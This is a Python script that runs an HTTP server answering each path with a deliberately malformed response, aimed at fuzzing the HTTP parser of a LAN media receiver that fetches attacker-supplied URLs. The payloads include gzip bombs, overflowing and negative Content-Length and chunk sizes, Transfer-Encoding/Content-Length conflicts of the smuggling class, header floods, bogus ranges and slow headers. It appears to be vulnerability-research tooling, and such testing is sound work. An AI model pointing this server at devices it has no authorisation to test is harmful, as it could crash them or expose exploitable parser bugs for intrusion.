#!/usr/bin/env python3
"""badhttp_server.py - serve MALFORMED HTTP RESPONSES to stress the target's HTTP
client/parser (no JS, no page: the Default Media Receiver fetches any URL we give it,
so its response parser is LAN-reachable). Each path returns a hand-crafted response.
Runs on mido. Usage: python3 badhttp_server.py [port]
"""
import argparse, socket, socketserver, sys, zlib, gzip, struct, threading, time

GOOD = b"G" * 4096

def gzbomb(declared_ratio=1024, out=b"A"*1024*1024):
    co = zlib.compressobj(9, zlib.DEFLATED, 15+16)
    return co.compress(out) + co.flush()

class H(socketserver.BaseRequestHandler):
    def handle(self):
        try:
            self.data = b""
            while b"\r\n\r\n" not in self.data:
                c = self.request.recv(4096)
                if not c: return
                self.data += c
            line = self.data.split(b"\r\n")[0].decode("latin1")
            parts = line.split(" ")
            path = parts[1] if len(parts) > 1 else "/"
            self.route(path)
        except Exception as e:
            try: self.request.close()
            except Exception: pass

    def send_raw(self, buf, close=True):
        try:
            self.request.sendall(buf)
            if close:
                try: self.request.shutdown(socket.SHUT_WR)
                except Exception: pass
                time.sleep(0.2)
        except Exception: pass

    def route(self, path):
        p = path.split("?")[0].strip("/")
        S = b"HTTP/1.1 200 OK\r\n"
        H_ = lambda extra: S + extra + b"\r\n"

        if p == "ok":
            self.send_raw(H_(b"Content-Type: video/mp4\r\nContent-Length: 4096\r\nConnection: close\r\n\r\n") + GOOD)
        elif p == "cl_long":            # Content-Length > body then close
            self.send_raw(H_(b"Content-Type: video/mp4\r\nContent-Length: 999999\r\nConnection: close\r\n\r\n") + GOOD)
        elif p == "cl_huge":            # absurd Content-Length
            self.send_raw(H_(b"Content-Type: video/mp4\r\nContent-Length: 18446744073709551615\r\nConnection: close\r\n\r\n") + GOOD)
        elif p == "cl_neg":
            self.send_raw(H_(b"Content-Type: video/mp4\r\nContent-Length: -1\r\nConnection: close\r\n\r\n") + GOOD)
        elif p == "cl_zero":
            self.send_raw(H_(b"Content-Type: video/mp4\r\nContent-Length: 0\r\nConnection: close\r\n\r\n") + GOOD)
        elif p == "chunk_bad_size":     # chunk size not hex
            b = H_(b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n") + b"ZZZZ\r\nAAAA\r\n0\r\n\r\n"
            self.send_raw(b)
        elif p == "chunk_huge":
            b = H_(b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n") + b"7fffffffffffffff\r\n" + GOOD
            self.send_raw(b)
        elif p == "chunk_neg":
            b = H_(b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n") + b"-1\r\nAAAA\r\n0\r\n\r\n"
            self.send_raw(b)
        elif p == "chunk_conflict":     # both TE and CL -> smuggling class
            b = H_(b"Content-Length: 5\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n") + b"0\r\n\r\nXXXXX"
            self.send_raw(b)
        elif p == "chunk_unterminated":
            self.send_raw(H_(b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n") + b"10\r\n" + b"A"*16)
        elif p == "gzip_corrupt":
            g = bytearray(gzbomb()); g[len(g)//2] ^= 0xff
            self.send_raw(H_(b"Content-Encoding: gzip\r\nConnection: close\r\n\r\n") + bytes(g))
        elif p == "gzip_bomb":
            self.send_raw(H_(b"Content-Encoding: gzip\r\nContent-Type: video/mp4\r\nConnection: close\r\n\r\n") + gzbomb())
        elif p == "gzip_trunc":
            g = gzbomb(); self.send_raw(H_(b"Content-Encoding: gzip\r\nConnection: close\r\n\r\n") + g[:20])
        elif p == "deflate_raw":
            co = zlib.compressobj(9, zlib.DEFLATED, -15)
            self.send_raw(H_(b"Content-Encoding: deflate\r\nConnection: close\r\n\r\n") + co.compress(b"A"*4096)+co.flush())
        elif p == "hdr_flood":
            extra = b"".join(b"X-P%d: %s\r\n" % (i, b"B"*4000) for i in range(20))
            self.send_raw(H_(extra + b"Content-Length: 4096\r\nConnection: close\r\n\r\n") + GOOD)
        elif p == "hdr_inject":
            self.send_raw(b"HTTP/1.1 200 OK\r\nX-A: 1\r\nInjected: yes\r\nContent-Length: 16\r\nConnection: close\r\n\r\n" + b"A"*16)
        elif p == "bad_status":
            self.send_raw(b"HTTP/1.1 999 Weird Thing\r\nContent-Length: 16\r\nConnection: close\r\n\r\n" + b"A"*16)
        elif p == "http09":
            self.send_raw(GOOD)
        elif p == "no_cl_close":
            self.send_raw(b"HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n" + GOOD)
        elif p == "range_overlap":
            self.send_raw(b"HTTP/1.1 206 Partial Content\r\nContent-Range: bytes 0-4095/100\r\nContent-Length: 4096\r\nConnection: close\r\n\r\n" + GOOD)
        elif p == "range_huge":
            self.send_raw(b"HTTP/1.1 206 Partial Content\r\nContent-Range: bytes 0-18446744073709551615/10\r\nContent-Length: 4096\r\nConnection: close\r\n\r\n" + GOOD)
        elif p == "range_neg":
            self.send_raw(b"HTTP/1.1 206 Partial Content\r\nContent-Range: bytes -1--1/10\r\nContent-Length: 16\r\nConnection: close\r\n\r\n" + b"A"*16)
        elif p == "continue_abuse":
            self.request.sendall(b"HTTP/1.1 100 Continue\r\n\r\n")
            time.sleep(0.3)
            self.request.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 16\r\nConnection: close\r\n\r\n" + b"A"*16)
            time.sleep(0.2)
        elif p == "slow_headers":
            for i in range(10):
                try: self.request.sendall(b"X-Slow%d: %d\r\n" % (i, i)); time.sleep(0.4)
                except Exception: return
            try:
                self.request.sendall(b"Content-Length: 16\r\nConnection: close\r\n\r\n" + b"A"*16)
            except Exception: pass
        elif p == "status_404_cl":
            self.send_raw(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
        else:
            self.send_raw(H_(b"Content-Type: video/mp4\r\nContent-Length: 4096\r\nConnection: close\r\n\r\n") + GOOD)

class TS(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

if __name__ == "__main__":
    ap = argparse.ArgumentParser(); ap.add_argument("port", type=int, nargs="?", default=8090)
    a = ap.parse_args()
    srv = TS(("0.0.0.0", a.port), H)
    print(f"badhttp serving on :{a.port}", flush=True)
    srv.serve_forever()
